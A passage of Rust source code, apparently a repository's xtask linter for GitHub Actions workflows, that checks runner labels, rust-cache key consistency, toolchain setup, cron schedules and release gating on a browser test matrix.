        if let Some(j) = ci_job::job(&job.id).filter(|j| j.workflow == file) {
            for c in COMPONENTS.iter().filter(|c| {
                j.tools.iter().any(|t| t.what == **c)
                    && !job
                        .body
                        .lines()
                        .any(|l| l.starts_with("components:") && l.contains(*c))
            }) {
                out.push(format!(
                    "{file}: job `{}` runs `{c}`, which the minimal toolchain profile omits; \
                     its `Install Rust toolchain` step must declare `components: …{c}…`",
                    job.id
                ));
            }
        }
        out.extend(host_problem(file, job));
        if let Some(rule) = shards(&job.id)
            && ci_job::job(&job.id).is_some_and(|j| j.workflow == file)
        {
            out.extend(shard_problems(file, job, rule.n));
        }
        let refs_selector = job
            .if_expr
            .as_deref()
            .is_some_and(|e| e.contains(&format!("needs.{SELECTOR_JOB}")));
        match filtered.iter().find(|j| j.name == job.id) {
            Some(j) => {
                let want = filtered_if(&j.output_key());
                if !job.needs.iter().any(|n| n == SELECTOR_JOB) {
                    out.push(format!(
                        "{file}: path-filtered job `{}` must `needs: {SELECTOR_JOB}`",
                        job.id
                    ));
                }
                if job.if_expr.as_deref() != Some(want.as_str()) {
                    out.push(format!(
                        "{file}: path-filtered job `{}` must carry `if: {want}`, found {:?}",
                        job.id, job.if_expr
                    ));
                }
                // The selection narrows the test job only through its entry step's env.
                if j.name == "test" && !job.body.lines().any(|l| l.trim() == test_packages_env()) {
                    out.push(format!(
                        "{file}: job `test` must pass `{}` to its entry point",
                        test_packages_env()
                    ));
                }
            }
            None if refs_selector => out.push(format!(
                "{file}: job `{}` is filtered in the workflow but not in xtask/src/gate_map.rs",
                job.id
            )),
            None => {}
        }
    }
    // A job the map selects by path (`gate_map::PATH_JOBS`) is itself the required check: a
    // skipped one reports success, and its `if:` runs it when the selector fails. The tier jobs
    // are rolled into one check instead, so the ruleset names one check, not one per job.
    let by_tier = filtered
        .iter()
        .any(|j| gate_map::HOSTED.iter().any(|(name, _)| *name == j.name));
    if by_tier && !wf.jobs.iter().any(|j| j.id == ROLLUP_JOB) {
        out.push(format!(
            "{file}: jobs the map may skip need the `{ROLLUP_JOB}` roll-up, the one required \
             check a skipped job cannot block"
        ));
    }

    for j in JOBS.iter().filter(|j| j.workflow == file) {
        if !wf.jobs.iter().any(|w| w.id == j.name) {
            out.push(format!(
                "{file}: entry point `ci-job {}` has no workflow job",
                j.name
            ));
        }
    }
    if !filtered.is_empty() {
        match wf.jobs.iter().find(|w| w.id == SELECTOR_JOB) {
            None => out.push(format!(
                "{file}: path-filtered jobs exist but the `{SELECTOR_JOB}` selector job does not"
            )),
            Some(sel) => {
                let keys = filtered.iter().map(|j| j.output_key()).chain(
                    filtered
                        .iter()
                        .any(|j| j.name == "test")
                        .then(|| TEST_PACKAGES_OUTPUT.to_owned()),
                );
                for key in keys {
                    let want = selector_output(&key);
                    if !sel.body.lines().any(|l| l.trim() == want) {
                        out.push(format!(
                            "{file}: `{SELECTOR_JOB}` must declare the output `{want}`"
                        ));
                    }
                }
            }
        }
    }
    out
}

/// A registered job whose `runs-on` is not its registered host.
fn host_problem(file: &str, job: &Job) -> Option<String> {
    let j = ci_job::job(&job.id).filter(|j| j.workflow == file)?;
    let want = match j.host {
        ci_job::Host::MacOs => "macos-",
        ci_job::Host::Any => "ubuntu-",
    };
    (!job.runs_on.as_deref().is_some_and(|r| r.starts_with(want))).then(|| {
        format!(
            "{file}: job `{}` must run on `{want}*` (its registered host, which decides \
             whether act runs it), found {:?}",
            job.id, job.runs_on
        )
    })
}

/// The suffix of a runner label GitHub moves to a new image on its own date. Such a label is a
/// range, not a pin (DL-357): the image a job runs on would change with nobody deciding it.
const FLOATING_LABEL: &str = "-latest";

/// One label as written: trailing comment removed, quotes gone.
fn label(raw: &str) -> String {
    let t = match action_pins::comment_at(raw) {
        Some(c) => raw[..c].trim(),
        None => raw.trim(),
    };
    unquote(t)
}

/// The labels `job` may run on, or why they cannot be read. A `runs-on` built from a matrix key
/// (`${{ matrix.os }}`) yields every value that key takes in the job's matrix, `include:` entries
/// included; any other expression is unreadable, never assumed exact.
fn runner_labels(job: &Job) -> std::result::Result<Vec<String>, String> {
    let Some(raw) = job.runs_on.as_deref() else {
        return Ok(Vec::new());
    };
    let v = label(raw);
    let list = |inner: &str| -> std::result::Result<Vec<String>, String> {
        split_flow(inner, ',')
            .map(|items| {
                items
                    .iter()
                    .map(|i| label(i))
                    .filter(|i| !i.is_empty())
                    .collect()
            })
            .ok_or_else(|| format!("has an unbalanced `runs-on: {v}`"))
    };
    if v.is_empty() {
        return Err("has a block `runs-on:` this check cannot read; write the label inline".into());
    }
    if let Some(inner) = v.strip_prefix('[').and_then(|r| r.strip_suffix(']')) {
        return list(inner);
    }
    if !v.contains("${{") {
        return Ok(vec![v]);
    }
    let key = v
        .strip_prefix("${{")
        .and_then(|r| r.strip_suffix("}}"))
        .and_then(|e| e.trim().strip_prefix("matrix."))
        .filter(|k| !k.is_empty() && k.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_'))
        .ok_or_else(|| {
            format!(
                "builds `runs-on: {v}` from an expression this check cannot resolve; name the \
                 label, or `${{{{ matrix.<key> }}}}`"
            )
        })?;
    let mut out = Vec::new();
    for line in job.strategy.iter().flat_map(|s| &s.matrix_lines) {
        let t = line.strip_prefix("- ").unwrap_or(line);
        let Some(c) = action_pins::mapping_colon(t) else {
            continue;
        };
        if unquote(t[..c].trim()) != key {
            continue;
        }
        let value = label(&t[c + 1..]);
        match value.strip_prefix('[').and_then(|r| r.strip_suffix(']')) {
            Some(inner) => out.extend(list(inner)?),
            None if value.is_empty() => {
                return Err(format!(
                    "builds `runs-on` from matrix key `{key}`, whose block value this check \
                     cannot read"
                ));
            }
            None => out.push(value),
        }
    }
    if out.is_empty() {
        return Err(format!(
            "builds `runs-on: {v}` from matrix key `{key}`, which its matrix never sets"
        ));
    }
    Ok(out)
}

/// Problems with the runner labels in `wf`: none may float, and, in a workflow act reads, a
/// Linux job runs on the one label act maps ([`crate::act::UBUNTU_LABEL`]).
pub fn runner_label_problems(file: &str, wf: &Workflow, act_reads: bool) -> Vec<String> {
    let mut out = Vec::new();
    for job in &wf.jobs {
        let labels = match runner_labels(job) {
            Ok(l) => l,
            Err(why) => {
                out.push(format!("{file}: job `{}` {why}", job.id));
                continue;
            }
        };
        for l in labels {
            if l.to_ascii_lowercase().ends_with(FLOATING_LABEL) {
                out.push(format!(
                    "{file}: job `{}` runs on `{l}`, a floating label GitHub moves to a new image \
                     on its own date; name the exact image it means today (DL-357)",
                    job.id
                ));
            } else if act_reads && l.starts_with("ubuntu-") && l != crate::act::UBUNTU_LABEL {
                out.push(format!(
                    "{file}: job `{}` runs on `{l}`, but act maps only `{}` (`-P` in \
                     xtask/src/act.rs); locally it would run on an image nobody chose, or not at \
                     all",
                    job.id,
                    crate::act::UBUNTU_LABEL
                ));
            }
        }
    }
    out
}

/// Problems with a job registered as [`Hosted::InlineScript`]: it is one `run:` script, it takes
/// no action, and the script passes the rule its entry point registered.
///
/// No action at all, not "no checkout": the job judges a pull request without running anything
/// from it, and any action is code this file does not hold to the rule.
fn inline_script_problems(
    file: &str,
    job: &Job,
    script_problems: fn(&str) -> Vec<String>,
) -> Vec<String> {
    let mut out: Vec<String> = job
        .steps
        .iter()
        .filter_map(|s| s.uses.as_deref())
        .map(|u| {
            format!(
                "{file}: job `{}` uses `{u}`, but it takes no action: it judges a pull request \
                 and must not run code from it, so it is one inline script",
                job.id
            )
        })
        .collect();
    let scripts: Vec<&str> = job.steps.iter().filter_map(|s| s.run.as_deref()).collect();
    match scripts.as_slice() {
        [script] => out.extend(
            script_problems(script)
                .into_iter()
                .map(|p| format!("{file}: job `{}` {p}", job.id)),
        ),
        _ => out.push(format!(
            "{file}: job `{}` must hold exactly one `run:` script, found {}",
            job.id,
            scripts.len()
        )),
    }
    out
}

/// Problems with a repository-local composite action used as setup. `src` is its `action.yml`,
/// `None` when absent. A check hidden in one would run outside every entry point.
pub fn local_action_problems(file: &str, uses: &str, src: Option<&str>) -> Vec<String> {
    let Some(src) = src else {
        return vec![format!("{file}: `uses: {uses}` names no {uses}/action.yml")];
    };
    let mut out = Vec::new();
    if !src.lines().any(|l| l.trim() == "using: composite") {
        out.push(format!("{file}: `{uses}` is not a composite action"));
    }
    if src
        .lines()
        .any(|l| !l.trim_start().starts_with('#') && l.contains("xtask"))
    {
        out.push(format!(
            "{file}: local action `{uses}` calls xtask; checks belong in a `cargo xtask ci-job` \
             entry point, a local action only sets up"
        ));
    }
    out
}

/// The env-var prefixes rust-cache hashes into its key (its `env-vars` default).
const CACHE_ENV_PREFIXES: [&str; 6] = ["CARGO", "CC", "CFLAGS", "CXX", "CMAKE", "RUST"];

fn hashed_by_rust_cache(key: &str) -> bool {
    CACHE_ENV_PREFIXES.iter().any(|p| key.starts_with(p))
}

/// The workflow-level `env:` entries rust-cache hashes, each key with its value unquoted.
fn workflow_cache_env(src: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    let mut inside = false;
    for line in src.lines() {
        if !line.starts_with(' ') && !line.is_empty() && !line.starts_with('#') {
            inside = line.trim_end() == "env:";
            continue;
        }
        let t = match action_pins::comment_at(line) {
            Some(c) => line[..c].trim(),
            None => line.trim(),
        };
        if !inside || t.is_empty() {
            continue;
        }
        if let Some((k, v)) = split_key(t).filter(|(k, _)| hashed_by_rust_cache(k)) {
            out.push((k.to_owned(), unquote(v)));
        }
    }
    out
}

/// The env rust-cache hashes in `job` of the workflow `src`: the workflow's `env:`, with the job's
/// own `env:` over it. A step's own `env:` is not in it; [`rustup_home_problems`] refuses one that
/// moves the rustup home.
fn job_cache_env(src: &str, job: &Job) -> Vec<(String, String)> {
    let mut env: std::collections::BTreeMap<String, String> =
        workflow_cache_env(src).into_iter().collect();
    for (k, v) in job.env.iter().filter(|(k, _)| hashed_by_rust_cache(k)) {
        env.insert(k.clone(), v.clone());
    }
    env.into_iter().collect()
}

/// The rustup home every job under the warm's shared key installs its toolchain into, declared
/// at job or workflow level so the toolchain step, the rust-cache step and the build all see it.
///
/// WHY a home of its own: rust-cache hashes the rustc of EVERY toolchain `rustup toolchain list`
/// names, not only the active one (`getRustVersions` in src/config.ts at the pin), and the
/// hosted image ships its own `stable` in the default home. In the default home, an image update
/// that moves that `stable` moves the key while the pin stays put, and a pull request then misses
/// the warm cache and builds cold. In this home the only toolchain is the one the toolchain step
/// installs, the pin, and the home's path is itself in the hashed env (`RUST` prefix).
/// `add-rust-environment-hash-key: false` is not the way out: at the pin it drops the lockfile
/// and manifest hash too, and with it the restore key a lockfile change falls back to. An
/// absolute path, because rustup does not expand `~`; ubuntu-24.04's `HOME` is `/home/runner`,
/// act's too.
pub const PINNED_RUSTUP_HOME: &str = "/home/runner/.rustup-pinned";

/// Problems with the rustup home of `job` (in `file`, text `src`): the pinned home must be in the
/// env it hashes, no step may move it, and the toolchain must be installed before rust-cache
/// hashes the toolchains it finds.
fn rustup_home_problems(file: &str, src: &str, job: &Job) -> Vec<String> {
    let short = file.rsplit('/').next().unwrap_or(file);
    let id = &job.id;
    let mut out = Vec::new();
    let home = job_cache_env(src, job)
        .into_iter()
        .find(|(k, _)| k == "RUSTUP_HOME")
        .map(|(_, v)| v);
    if home.as_deref() != Some(PINNED_RUSTUP_HOME) {
        out.push(format!(
            "{short}: the {id} job's `RUSTUP_HOME` is {home:?}, not `{PINNED_RUSTUP_HOME}` at job \
             or workflow level; rust-cache hashes every toolchain in the rustup home, so the \
             runner image's own toolchain would move the key"
        ));
    }
    for st in &job.steps {
        if let Some((k, _)) = st.env.iter().find(|(k, _)| k.starts_with("RUSTUP")) {
            out.push(format!(
                "{short}: step `{}` of the {id} job sets its own `{k}`; the toolchain it \
                 installs or the rustc the key hashes would not be the pinned home's",
                st.name.as_deref().unwrap_or("<unnamed>")
            ));
        }
    }
    let at = |want: &str| {
        job.steps
            .iter()
            .position(|s| s.uses.as_deref().is_some_and(|u| u.starts_with(want)))
    };
    match (at(TOOLCHAIN_ACTION), at(RUST_CACHE)) {
        (Some(t), Some(c)) if t < c => {}
        (t, c) => out.push(format!(
            "{short}: the {id} job installs the toolchain at step {t:?} and runs rust-cache at \
             step {c:?}; the key hashes the toolchains the rustup home holds when rust-cache runs"
        )),
    }
    out
}

/// The value of `key:` on a line of `job`'s body, the first one.
fn body_value(job: &Job, key: &str) -> Option<String> {
    job.body
        .lines()
        .find_map(|l| l.trim().strip_prefix(&format!("{key}:")))
        .map(|v| unquote(v.trim()))
}

/// The jobs that restore the cache the merge into main warms, each in its workflow file. Neither
/// workflow runs on a push to main, so a job with a cache of its own restores nothing a run did
/// not itself save, and saves only to its own ref. The test job's build, xtask's for the
/// selector, and the e2e jobs' three binaries are each built by the warm job (`ci-job
/// cache-warm`).
const WARM_CACHE_JOBS: [(&str, &str); 4] = [
    (ci_job::CI_WORKFLOW, "test"),
    (ci_job::CI_WORKFLOW, SELECTOR_JOB),
    (ci_job::CI_WORKFLOW, ci_job::E2E),
    (ci_job::E2E_FULL_WORKFLOW, ci_job::E2E_FULL),
];

/// The action whose key the warm job looks up and saves.
const RUST_CACHE: &str = "Swatinem/rust-cache@";
/// The `id:` of the warm job's lookup step, which every later step reads.
const CACHE_LOOKUP_ID: &str = "cache-lookup";
/// The `if:` every step after the lookup carries: a step runs only on a miss. `!= 'true'` and not
/// `== 'false'`, so a lookup that errors or reports nothing still builds.
const CACHE_MISS_IF: &str = "steps.cache-lookup.outputs.cache-hit != 'true'";
/// rust-cache inputs that never enter its key, so the lookup and the saving step may differ in
/// them: the lookup must not save, and only the saving step's failure policy matters.
const NOT_KEY_INPUTS: [&str; 3] = ["lookup-only", "save-if", "cache-on-failure"];

fn with_value(s: &Step, key: &str) -> Option<String> {
    s.with
        .iter()
        .find(|(k, _)| k == key)
        .map(|(_, v)| v.clone())
}

fn is_lookup(s: &Step) -> bool {
    with_value(s, "lookup-only").as_deref() == Some("true")
}

fn warm_cache_steps(job: &Job) -> Vec<&Step> {
    job.steps
        .iter()
        .filter(|s| s.uses.as_deref().is_some_and(|u| u.starts_with(RUST_CACHE)))
        .collect()
}

/// Problems with when the warm job builds. It runs on every merge into main, so the decision to
/// build is taken inside the job: a rust-cache lookup with the saving step's exact key, and every
/// later step only on a miss. An exact hit has nothing to save, so building then is a cold build
/// for nothing; a workflow-level path filter would decide the same thing out of the gate map's
/// sight, from a path list that is not the key.
fn warm_trigger_problems(warm: &Workflow, w: &Job) -> Vec<String> {
    let f = ci_job::CACHE_WARM_WORKFLOW;
    let mut out: Vec<String> = path_filters(warm)
        .into_iter()
        .map(|t| {
            format!(
                "{f}: workflow-level `{t}` decides whether the warm builds out of the gate map's \
                 sight; the job decides it itself, from the cache key (step `{CACHE_LOOKUP_ID}`)"
            )
        })
        .collect();
    let caches = warm_cache_steps(w);
    let lookups: Vec<&Step> = caches.iter().copied().filter(|s| is_lookup(s)).collect();
    let savers: Vec<&Step> = caches.iter().copied().filter(|s| !is_lookup(s)).collect();
    let (lookup, saver) = match (lookups.as_slice(), savers.as_slice()) {
        ([l], [s]) => (*l, *s),
        _ => {
            out.push(format!(
                "{f}: the `{}` job must hold one rust-cache step with `lookup-only: true` and one \
                 that saves, found {} and {}",
                w.id,
                lookups.len(),
                savers.len()
            ));
            return out;
        }
    };
    if lookup.id.as_deref() != Some(CACHE_LOOKUP_ID) {
        out.push(format!(
            "{f}: the lookup step's `id:` is {:?}; every later step reads `{CACHE_LOOKUP_ID}`",
            lookup.id
        ));
    }
    if with_value(lookup, "save-if").as_deref() != Some("false") {
        out.push(format!(
            "{f}: the lookup step must say `save-if: false`; its post step would otherwise save \
             under the same key"
        ));
    }
    let key_inputs = |s: &Step| {
        let mut v: Vec<(String, String)> = s
            .with
            .iter()
            .filter(|(k, _)| !NOT_KEY_INPUTS.contains(&k.as_str()))
            .cloned()
            .collect();
        v.sort();
        v
    };
    let (lk, sk) = (key_inputs(lookup), key_inputs(saver));
    if lk != sk {
        out.push(format!(
            "{f}: the lookup step's key inputs are {lk:?}, the saving step's {sk:?}; a lookup of \
             another key says nothing about the one saved"
        ));
    }
    if lookup.uses != saver.uses {
        out.push(format!(
            "{f}: the lookup runs {:?}, the saving step {:?}; one version computes one key",
            lookup.uses, saver.uses
        ));
    }
    for s in [lookup, saver] {
        if !s.env.is_empty() {
            out.push(format!(
                "{f}: a rust-cache step carries its own `env:` {:?}; rust-cache hashes env into \
                 the key, so the lookup and the save would hash different env",
                s.env
            ));
        }
    }
    let at = |p: &Step| w.steps.iter().position(|s| std::ptr::eq(s, p));
    let (Some(l), Some(s)) = (at(lookup), at(saver)) else {
        return out;
    };
    let toolchain = w.steps.iter().position(|s| {
        s.uses
            .as_deref()
            .is_some_and(|u| u.starts_with(TOOLCHAIN_ACTION))
    });
    if !toolchain.is_some_and(|t| t < l) {
        out.push(format!(
            "{f}: the toolchain is installed at step {toolchain:?}, not before the lookup (step \
             {l}); the key hashes the rustc it finds"
        ));
    }
    // A step ahead of the lookup cannot be gated by it, so it runs on a hit.
    for st in &w.steps[..l] {
        let first = st
            .uses
            .as_deref()
            .is_some_and(|u| u.starts_with(CHECKOUT_ACTION) || u.starts_with(TOOLCHAIN_ACTION));
        if !first {
            out.push(format!(
                "{f}: step `{}` comes before the lookup, so an exact key hit still runs it; only \
                 the checkout and the toolchain the key hashes go first",
                st.name.as_deref().unwrap_or("<unnamed>")
            ));
        }
    }
    for st in &w.steps[l + 1..] {
        let name = st.name.as_deref().unwrap_or("<unnamed>");
        if st.if_expr.as_deref() != Some(CACHE_MISS_IF) {
            out.push(format!(
                "{f}: step `{name}` runs after the lookup without `if: {CACHE_MISS_IF}`, so an \
                 exact key hit still runs it"
            ));
        }
    }
    if s < l {
        out.push(format!(
            "{f}: the saving step comes before the lookup; the lookup must decide first"
        ));
        return out;
    }
    for st in &w.steps[l + 1..s] {
        if let Some(u) = st.uses.as_deref() {
            out.push(format!(
                "{f}: `uses: {u}` sits between the lookup and the saving step; an action there can \
                 change the toolchain or env the key hashes"
            ));
        }
    }
    out
}

/// Problems with the cache the merge into main warms against the one each restoring job
/// restores: a key input that differs is a cache that job never hits, silently. `sources` holds
/// the text of each workflow [`WARM_CACHE_JOBS`] names, by file.
pub fn cache_warm_problems(sources: &[(&str, &str)], warm_src: &str) -> Vec<String> {
    let Ok(warm) = parse(warm_src) else {
        return vec!["the cache-warm workflow does not parse".to_owned()];
    };
    let find = |wf: &Workflow, id: &str| wf.jobs.iter().find(|j| j.id == id).map(|j| (*j).clone());
    let Some(w) = find(&warm, ci_job::CACHE_WARM) else {
        return vec!["cache-warm.yml has no `cache-warm` job".to_owned()];
    };
    let warm_env = job_cache_env(warm_src, &w);
    let mut out = warm_trigger_problems(&warm, &w);
    out.extend(rustup_home_problems(
        ci_job::CACHE_WARM_WORKFLOW,
        warm_src,
        &w,
    ));
    // The saving step's key is the one a restorer must hit; the lookup is held equal to it above.
    let saving_key = warm_cache_steps(&w)
        .into_iter()
        .find(|s| !is_lookup(s))
        .and_then(|s| with_value(s, "shared-key"));
    for (file, id) in WARM_CACHE_JOBS {
        let short = file.rsplit('/').next().unwrap_or(file);
        let Some(src) = sources.iter().find(|(f, _)| *f == file).map(|(_, s)| *s) else {
            out.push(format!(
                "{file}: not read, so its `{id}` job's cache is unchecked"
            ));
            continue;
        };
        let Ok(wf) = parse(src) else {
            out.push(format!("{file} does not parse"));
            continue;
        };
        let Some(job) = find(&wf, id) else {
            out.push(format!(
                "{short} has no `{id}` job to restore the warm cache"
            ));
            continue;
        };
        let job = &job;
        for key in ["shared-key", "toolchain"] {
            let a = body_value(job, key);
            let b = match key {
                "shared-key" => saving_key.clone(),
                _ => body_value(&w, key),
            };
            if a.is_none() || a != b {
                out.push(format!(
                    "{}: `{key}` is {b:?}, {short}'s {id} job restores {a:?}; the warm cache is \
                     never hit",
                    ci_job::CACHE_WARM_WORKFLOW
                ));
            }
        }
        // rust-cache keys only the runner's OS and architecture, never its image, so a warm built
        // on another image is still hit, and restores artifacts built against other system libs.
        if job.runs_on != w.runs_on {
            out.push(format!(
                "{}: `runs-on` is {:?}, {short}'s {id} job runs on {:?}; the cache key does not \
                 hold the image, so the run restores artifacts built on another one",
                ci_job::CACHE_WARM_WORKFLOW,
                w.runs_on,
                job.runs_on
            ));
        }
        if body_value(job, "save-if").as_deref() != Some("false") {
            out.push(format!(
                "{short}: the {id} job must restore the warm cache with `save-if: false`, so it \
                 never crowds the warm cache out"
            ));
        }
        let a = job_cache_env(src, job);
        if a != warm_env {
            out.push(format!(
                "{}: the env rust-cache hashes is {warm_env:?}, {short}'s {id} job's is {a:?}; \
                 the warm cache is never hit",
                ci_job::CACHE_WARM_WORKFLOW
            ));
        }
        out.extend(rustup_home_problems(file, src, job));
    }
    out
}

/// The `prefix-key` of every rust-cache step under the warm's shared key. The warm workflow is
/// an input of what the warm builds that rust-cache never hashes, so its hash goes in the key;
/// in `prefix-key`, because rust-cache drops `key` when `shared-key` is set. `v0-rust` is the
/// default prefix it replaces.
fn warm_prefix_key() -> String {
    format!(
        "v0-rust-${{{{ hashFiles('{}') }}}}",
        ci_job::CACHE_WARM_WORKFLOW
    )
}

/// Every rust-cache step, in any workflow in `sources` (file, text), that saves or restores the
/// warm's shared key must carry [`warm_prefix_key`] exactly: a step without it, or hashing another
/// file, computes a key the other side never does, so the warm cache is silently never hit.
pub fn warm_prefix_problems(sources: &[(&str, &str)]) -> Vec<String> {
    let want = warm_prefix_key();
    let Some(warm) = sources
        .iter()
        .find(|(f, _)| *f == ci_job::CACHE_WARM_WORKFLOW)
        .and_then(|(_, s)| parse(s).ok())
    else {
        return vec![format!(
            "{}: not read, so no rust-cache `prefix-key` is checked against it",
            ci_job::CACHE_WARM_WORKFLOW
        )];
    };
    let Some(w) = warm.jobs.iter().find(|j| j.id == ci_job::CACHE_WARM) else {
        return Vec::new();
    };
    let Some(shared) = warm_cache_steps(w)
        .into_iter()
        .find(|s| !is_lookup(s))
        .and_then(|s| with_value(s, "shared-key"))
    else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for (file, src) in sources {
        let Ok(wf) = parse(src) else {
            continue;
        };
        let short = file.rsplit('/').next().unwrap_or(file);
        for job in &wf.jobs {
            for s in warm_cache_steps(job) {
                if with_value(s, "shared-key").as_deref() != Some(shared.as_str()) {
                    continue;
                }
                let got = with_value(s, "prefix-key");
                if got.as_deref() == Some(want.as_str()) {
                    continue;
                }
                let who = if *file == ci_job::CACHE_WARM_WORKFLOW && job.id == ci_job::CACHE_WARM {
                    if is_lookup(s) {
                        "the lookup step".to_owned()
                    } else {
                        "the saving step".to_owned()
                    }
                } else {
                    format!("the {} job", job.id)
                };
                out.push(format!(
                    "{short}: {who} uses shared key `{shared}` with `prefix-key` {got:?}, not \
                     `{want}`; its key and the warm's differ, so the warm cache is never hit"
                ));
            }
        }
    }
    out
}

/// What security.yml's caches save under: only the scheduled and dispatched runs, on main.
const SAVE_OFF_PULL_REQUESTS: &str = "${{ github.event_name != 'pull_request' }}";

/// security.yml runs on main every other night, so its caches are main-scoped and a pull
/// request restores them; a pull request that saved would write a cache only its own merge ref can read.
pub fn security_cache_problems(src: &str) -> Vec<String> {
    let Ok(wf) = parse(src) else {
        return vec![format!("{} does not parse", ci_job::SECURITY_WORKFLOW)];
    };
    wf.jobs
        .iter()
        .filter(|j| j.body.contains("Swatinem/rust-cache@"))
        .filter(|j| body_value(j, "save-if").as_deref() != Some(SAVE_OFF_PULL_REQUESTS))
        .map(|j| {
            format!(
                "{}: the {} job's cache must say `save-if: {SAVE_OFF_PULL_REQUESTS}`, so a pull \
                 request never saves",
                ci_job::SECURITY_WORKFLOW,
                j.id
            )
        })
        .collect()
}

/// The events the whole browser matrix runs on (DL-716 item 3): weekly, Monday (DL-766), on
/// dispatch, and when the release calls it before publishing. Never a pull request or a push: a pull request runs one
/// WebKit project in ci.yml.
const E2E_FULL_EVENTS: [&str; 3] = ["schedule", "workflow_call", "workflow_dispatch"];

/// Problems with e2e-full.yml's triggers and concurrency. `src` is `None` when the file is
/// missing: then the whole matrix runs nowhere.
pub fn e2e_full_problems(src: Option<&str>) -> Vec<String> {
    let f = ci_job::E2E_FULL_WORKFLOW;
    let Some(src) = src else {
        return vec![format!(
            "{f}: missing, so the whole browser matrix runs nowhere (DL-716 item 3)"
        )];
    };
    let wf = match parse(src) {
        Ok(wf) => wf,
        Err(e) => return vec![format!("{f} does not parse: {e:#}")],
    };
    let mut out = Vec::new();
    match events(&wf) {
        Err(e) => out.push(format!("{f}: its triggers cannot be read: {e:#}")),
        Ok(mut ev) => {
            ev.sort();
            if ev != E2E_FULL_EVENTS {
                out.push(format!(
                    "{f}: runs on {ev:?}; the whole matrix runs on exactly {E2E_FULL_EVENTS:?}: \
                     weekly, Monday (DL-766), on dispatch, and when the release calls it \
                     (DL-716 item 3)"
                ));
            }
        }
    }
    let crons: Vec<String> = wf
        .on_lines
        .iter()
        .filter_map(|(_, t)| t.strip_prefix("- cron:"))
        .map(|v| unquote(v.trim()))
        .collect();
    if crons.len() != 1 {
        out.push(format!(
            "{f}: carries {} cron lines; the whole matrix runs on one schedule, weekly on \
             Monday (DL-766 item 2)",
            crons.len()
        ));
    }
    for c in &crons {
        let fields: Vec<&str> = c.split_whitespace().collect();
        let number = |s: &str| !s.is_empty() && s.bytes().all(|b| b.is_ascii_digit());
        let weekly_monday = matches!(fields.as_slice(), [m, h, "*", "*", "1"]
            if number(m) && number(h));
        if !weekly_monday {
            out.push(format!(
                "{f}: cron `{c}` does not run weekly on Monday; write `M H * * 1` \
                 (DL-766 item 2)"
            ));
        }
    }
    let lines: Vec<&str> = src.lines().collect();
    let group = lines
        .iter()
        .position(|l| l.trim_end() == "concurrency:")
        .and_then(|at| {
            lines[at + 1..]
                .iter()
                .take_while(|l| l.is_empty() || l.starts_with(' ') || l.starts_with('#'))
                .find_map(|l| l.trim().strip_prefix("group:"))
        });
    match group {
        None => out.push(format!("{f}: no top-level `concurrency:` group")),
        Some(g) if g.contains("github.workflow") => out.push(format!(
            "{f}: concurrency group `{}` is built from `github.workflow`, which a called \
             workflow reads as its caller's name, so the release's call would share the \
             release's group",
            g.trim()
        )),
        Some(_) => {}
    }
    out
}

/// The workflow names a `workflow_run` trigger lists under `workflows:`, one `- name` a line. Any
/// other form is refused rather than read as an empty list.
fn watched_workflows(wf: &Workflow) -> std::result::Result<Vec<String>, String> {
    let at = wf
        .on_lines
        .iter()
        .position(|(_, t)| t.starts_with("workflows:"))
        .ok_or("no `workflows:` under `on:`")?;
    let (indent, text) = &wf.on_lines[at];
    if text != "workflows:" {
        return Err(format!(
            "`{text}`: write the list one `- name` a line below `workflows:`"
        ));
    }
    let mut out = Vec::new();
    for (i, t) in &wf.on_lines[at + 1..] {
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        if i <= indent {
            break;
        }
        let item = t
            .strip_prefix("- ")
            .ok_or_else(|| format!("`{t}` under `workflows:` is not `- name`"))?;
        out.push(unquote(item.trim()));
    }
    Ok(out)
}

/// Every workflow with a `schedule:` trigger that `watcher` (scheduled-failure.yml) does not list
/// by its `name:`. A scheduled run that fails notifies nobody by itself, and `workflow_run`
/// matches a workflow by that name, so a workflow without one cannot be watched at all.
pub fn scheduled_watch_problems(
    workflows: &[(String, Workflow)],
    watcher: &Workflow,
) -> Vec<String> {
    let w = ci_job::SCHEDULED_FAILURE_WORKFLOW;
    let watched = match watched_workflows(watcher) {
        Ok(list) => list,
        Err(why) => return vec![format!("{w}: its watch list cannot be read: {why}")],
    };
    let mut out = Vec::new();
    for (file, wf) in workflows {
        let scheduled = match events(wf) {
            Ok(ev) => ev.iter().any(|e| e == "schedule"),
            Err(e) => {
                out.push(format!(
                    "{file}: its triggers cannot be read, so whether a scheduled failure is \
                     watched is unknown: {e:#}"
                ));
                continue;
            }
        };
        if !scheduled {
            continue;
        }
        match &wf.name {
            None => out.push(format!(
                "{file}: it runs on a schedule but has no top-level `name:`, the name {w}'s \
                 `workflow_run` matches"
            )),
            Some(n) if !watched.contains(n) => out.push(format!(
                "{file}: scheduled workflow `{n}` is not on {w}'s `workflows:` list, so a \
                 scheduled failure notifies nobody"
            )),
            Some(_) => {}
        }
    }
    out
}

/// What an `if:` must not hold in the release: each runs a job whatever its needs ended as.
const RUNS_PAST_A_FAILURE: [&str; 3] = ["always()", "failure()", "cancelled()"];

/// Problems with the release's gate on the whole browser matrix (DL-716 item 3): a job calls
/// e2e-full.yml, and every other job needs it, directly or through a job that does, with no
/// `if:` that runs it past a red matrix. The release publishes, so `problems` skips it; this is
/// the rule it is held to.
pub fn release_problems(src: &str) -> Vec<String> {
    let f = ci_job::RELEASE_WORKFLOW;
    let wf = match parse(src) {
        Ok(wf) => wf,
        Err(e) => return vec![format!("{f} does not parse: {e:#}")],
    };
    let target = format!("./{}", ci_job::E2E_FULL_WORKFLOW);
    let gates: Vec<&str> = wf
        .jobs
        .iter()
        .filter(|j| j.uses.as_deref() == Some(target.as_str()))
        .map(|j| j.id.as_str())
        .collect();
    if gates.is_empty() {
        return vec![format!(
            "{f}: no job calls `uses: {target}`, so a release publishes without the full \
             browser matrix (DL-716 item 3)"
        )];
    }
    let by_id = |id: &str| wf.jobs.iter().find(|j| j.id == id);
    let reaches_gate = |start: &Job| {
        let mut seen = std::collections::BTreeSet::new();
        let mut stack: Vec<&str> = start.needs.iter().map(String::as_str).collect();
        while let Some(id) = stack.pop() {
            if gates.contains(&id) {
                return true;
            }
            if seen.insert(id)
                && let Some(j) = by_id(id)
            {
                stack.extend(j.needs.iter().map(String::as_str));
            }
        }
        false
    };
    let mut out = Vec::new();
    for job in wf.jobs.iter().filter(|j| !gates.contains(&j.id.as_str())) {
        if !reaches_gate(job) {
            out.push(format!(
